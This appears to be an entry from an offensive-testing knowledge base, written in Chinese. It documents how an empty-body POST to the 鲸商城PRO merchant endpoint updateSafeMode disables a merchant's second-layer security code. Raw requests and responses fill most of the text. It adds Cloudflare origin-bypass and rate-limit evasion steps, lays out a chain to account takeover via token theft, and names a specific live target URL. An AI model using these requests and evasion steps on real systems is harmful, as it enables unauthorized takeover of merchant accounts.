# 鲸商城PRO 商户端 updateSafeMode 空 body 关闭二级安全码

## 1. 一句话

持任意有效 `Merchant-Token` 时，向 `POST /index.php/merchantApi/user/updateSafeMode` 投**空 body `{}`** 即返回 `code=1 success`，并把该账号 `safe_mode` 由 `1` 改为 `0`；无需 safecode、短信/邮箱验证码或原密码确认。

## 2. 前置条件

- 目标是鲸商城PRO / 同类 ThinkPHP8 多租户商城，商户端 `/merchantApi/` 可达。
- 一个有效商户 **Merchant-Token**（任何商户账号登录后签发）。请求头名就是 `Merchant-Token`，**不是** `Authorization: Bearer`，也不走 Cookie。
- 目标挂在 Cloudflare / 反向代理后时，直连源站：
  `curl --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP>`，必要时加 `X-Forwarded-Host: <front-host>` 绕过前置。
- 限速 ≥ 3.9s/发，逐发随机 `X-Forwarded-For`（与登录限流同源，见 kb 600）。

## 3. 原始请求（实测形态，凭据已脱敏）

### ① 基线：读当前账号

```http
POST /index.php/merchantApi/user/userinfo HTTP/1.1
Host: <HOST>
Merchant-Token: <MERCHANT_TOKEN>
Content-Type: application/json

{}
```

回显（200，约 2318B）：

```json
{"code":1,"msg":"success","data":{"id":73,"safe_mode":1,"safe_params":{"has_safecode":true}, "...": "..."}}
```

记录整包 md5（对 `time` 等易变字段做归一化后）。

### ② 打点：空 body 关闭

```http
POST /index.php/merchantApi/user/updateSafeMode HTTP/1.1
Host: <HOST>
Merchant-Token: <MERCHANT_TOKEN>
Content-Type: application/json

{}
```

回显（200，约 56B）：

```json
{"code":1,"msg":"success","time":1794651345}
```

**注意：body 里没有 safe_mode 字段，服务端仍按「默认关闭」落写。**

### ③ 复核：读回

同 ① 的请求，回显变为：

```json
{"code":1,"msg":"success","data":{"id":73,"safe_mode":0,"safe_params":{"has_safecode":true}, "...": "..."}}
```

`has_safecode` 仍为 `true`（安全码本身没被删，只是开关被关掉）。

### ④ 复原：用原值回写

```http
POST /index.php/merchantApi/user/updateSafeMode HTTP/1.1
Host: <HOST>
Merchant-Token: <MERCHANT_TOKEN>
Content-Type: application/json

{"safe_mode":1,"safe_params":{"has_safecode":true}}
```

回显 `{"code":1,"msg":"success"}`；再读 userinfo 应逐字节回到基线 md5 —— 证明这是一个**可控写**，不是单向破坏。

## 4. 判据

| 检查项 | 成立条件 |
|---|---|
| 接口接受空 body | `updateSafeMode {}` → `code=1` / `msg=success` |
| 状态真的落写 | 前后两次 `userinfo` 的 `safe_mode` 由 1 变 0 |
| 无二次因子 | body 未带 safecode / 验证码 / 原密码 |
| 可复原 | 回写原值后 userinfo md5 精确回到基线 |

四条全过 = 成立。

## 5. 失败常见原因

1. **401 / 未鉴权**：头名写成了 `Authorization: Bearer ...`。必须是 `Merchant-Token: <token>`。
2. **本机代理造出假 200**：必须 `--noproxy '*'`；python 用 `requests(trust_env=False)`。
3. **想改别的账号**：`updateSafeMode` 只作用于 token 自身 uid；body 注入 `id:1091` 无效，目标账号 userinfo md5 不变（跨租户写不成立）。
4. **返回 code≠1 且提示需要 safecode / 验证码 / 原密码**：该实例已修复或加了二次校验，本条不适用。
5. **CF 1015 / 403**：请求太快或 TLS 指纹被拦，降到 ≥3.9s/发并用 curl 直连源站。

## 6. 影响链

- `safe_mode=0` 的账号在登录时**直接跳过 safecode 层**（历史工单 #61986 / #60365 口径）。
- `Merchant-Token` 为不过期、不轮换的长效凭据（见 kb 1369），泄露后无法通过改密吊销。
- 组合路径：弱口令/枚举拿 token（kb 801 / 600 / 611） → 本接口静默摘掉二级验证 → 之后仅凭 用户名+口令 登录 → 账号接管。
- 本条严重度按“策略降级”定 medium，不单独构成接管，但是接管链的**门槛消除器**。

## 7. 出处

- 目标：`https://f.sdyck.com/index.php/merchantApi/user/updateSafeMode`（源站直连）
- 任务：task#6；finding_id=1732
- 2026-11-14 执行机五发闭环实测，落盘 `phase2_writes.jsonl` / `phase2b_safecheck.jsonl` / `write_matrix.tsv`